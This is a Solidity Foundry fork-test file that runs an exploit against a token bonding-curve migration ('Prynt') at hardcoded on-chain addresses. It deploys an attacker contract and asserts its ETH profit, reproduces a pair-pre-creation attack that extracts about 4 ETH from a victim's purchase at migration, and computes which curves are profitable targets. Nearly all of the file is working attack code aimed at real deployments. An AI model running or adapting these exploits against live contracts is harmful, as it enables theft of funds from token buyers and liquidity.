// SPDX-License-Identifier: MIT
// Run from broadcast/ after copying this file to broadcast/test/:
//   RPC_URL=<robinhood rpc> PIN=<block> forge test --match-path test/fork_PryntFresh.t.sol -vv
pragma solidity ^0.8.24;

import {PryntMigratorAttacker, IERC20, IWETH, IUniFactory, IUniRouter, IUniPair, ICurve, IMorpho} from "src/PryntMigratorAttacker.sol";

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function envUint(string calldata) external view returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function prank(address sender) external;
    function expectRevert() external;
}

contract PryntFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant CURVE   = 0xc0c5f6D32B9841b76B63FC10d0Ea82DBf84f8225;
    address constant TOKEN   = 0xA8ffc8eF61c43569166C877fc6A385c0e82c38f5;
    address constant WETH    = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
    address constant ROUTER  = 0x89e5DB8B5aA49aA85AC63f691524311AEB649eba;
    address constant FACTORY = 0x8bcEaA40B9AcdfAedF85AdF4FF01F5Ad6517937f;
    address constant MORPHO  = 0x9D53d5E3bd5E8d4Cbfa6DB1ca238AEA02E651010;
    address constant CURVE2  = 0x1417A6AC07764ba8939eBd520D93a37761E7E7E8; // v2 0x558153 curve (E0 0.031482)

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);

    receive() external payable {}

    function _net(uint256 realEth, uint256 realTok) internal pure returns (int256 net) {
        uint256 vEth = realEth + 1.5 ether;
        uint256 vTok = realTok + 279_900_000e18;
        uint256 curveIn = (realTok * vEth + (vTok - realTok) - 1) / (vTok - realTok);
        uint256 ethIn = (curveIn * 10000 + 9899) / 9900;
        while (ethIn - (ethIn * 100) / 10000 < curveIn) ethIn++;
        while (ethIn > 0 && (ethIn - 1) - ((ethIn - 1) * 100) / 10000 >= curveIn) ethIn--;
        uint256 fee = ethIn - curveIn;
        net = int256(realEth) - int256(fee);
    }

    function test_standalone_deploy_and_attack() public {
        vm.createSelectFork(vm.envString("RPC_URL"), vm.envUint("PIN"));
        vm.deal(address(this), 0);
        uint256 morphoBefore = IERC20(WETH).balanceOf(MORPHO);
        uint256 g0 = gasleft();
        PryntMigratorAttacker attacker = new PryntMigratorAttacker();
        uint256 deployGas = g0 - gasleft();
        uint256 g1 = gasleft();
        uint256 profit = attacker.attack(4.35 ether, 0.1 ether);
        uint256 attackGas = g1 - gasleft();
        emit log_named_uint("deploy_gas", deployGas);
        emit log_named_uint("attack_gas", attackGas);
        emit log_named_uint("profit_wei", profit);
        emit log_named_uint("profit_eth_18", profit);
        emit log_named_uint("contract_balance", address(this).balance);
        emit log_named_uint("morpho_weth_before", morphoBefore);
        emit log_named_uint("morpho_weth_after", IERC20(WETH).balanceOf(MORPHO));
        require(profit > 0.005 ether, "profit < 0.005 ETH");
        require(address(this).balance == profit, "profit not received");
        require(IERC20(WETH).balanceOf(MORPHO) == morphoBefore, "morpho fee/balance mismatch");
        // second attack must fail: curve migrated + canoncial pair exists
        vm.expectRevert();
        attacker.attack(4.35 ether, 0.1 ether);
    }

    function test_dossier_victim_repro() public {
        vm.createSelectFork(vm.envString("RPC_URL"), vm.envUint("PIN"));
        vm.deal(address(this), 20 ether);
        uint256 start = address(this).balance;
        ICurve(CURVE).buy{value: 0.000001 ether}(0, 0);
        require(IERC20(TOKEN).balanceOf(address(this)) >= 1 ether, "seed token");
        address pair = IUniFactory(FACTORY).createPair(TOKEN, WETH);
        IERC20(TOKEN).approve(ROUTER, type(uint256).max);
        IWETH(WETH).deposit{value: 4.25 ether}();
        IERC20(WETH).approve(ROUTER, type(uint256).max);
        IUniRouter(ROUTER).addLiquidity(TOKEN, WETH, 1 ether, 4.25 ether, 0, 0, address(this), block.timestamp);
        uint256 oldLP = IUniPair(pair).balanceOf(address(this));
        address victim = address(0xBEEF);
        vm.deal(victim, 10 ether);
        vm.prank(victim);
        ICurve(CURVE).buy{value: 10 ether}(0, 0);
        emit log_named_uint("victim_eth_spent", 10 ether - victim.balance);
        ICurve(CURVE).migrate();
        IUniPair(pair).approve(ROUTER, type(uint256).max);
        (, uint256 wethOut) = IUniRouter(ROUTER).removeLiquidity(TOKEN, WETH, oldLP, 0, 0, address(this), block.timestamp);
        IWETH(WETH).withdraw(wethOut);
        uint256 dumpAmt = IERC20(TOKEN).balanceOf(address(this));
        address[] memory path = new address[](2); path[0]=TOKEN; path[1]=WETH;
        IUniRouter(ROUTER).swapExactTokensForETHSupportingFeeOnTransferTokens(dumpAmt, 0, path, address(this), block.timestamp);
        uint256 profit = address(this).balance - start;
        emit log_named_uint("victim_path_profit_wei", profit);
        require(profit > 4 ether, "victim repro should net ~4.24 ETH");
    }

    function test_negative_curve_profit_math() public {
        vm.createSelectFork(vm.envString("RPC_URL"), vm.envUint("PIN"));
        (uint256 e0, uint256 t0) = ICurve(CURVE).getRealReserves();
        (uint256 e2, uint256 t2) = ICurve(CURVE2).getRealReserves();
        int256 netTarget = _net(e0, t0);
        int256 netSibling = _net(e2, t2);
        emit log_named_uint("target_realEth", e0);
        emit log_named_uint("target_realTok", t0);
        emit log_named_int("target_net_wei", netTarget);
        emit log_named_uint("sibling_realEth", e2);
        emit log_named_uint("sibling_realTok", t2);
        emit log_named_int("sibling_net_wei", netSibling);
        require(netTarget > 0.005 ether, "target should be positive");
        require(netSibling < 0, "v2 sibling should be negative");
    }
}
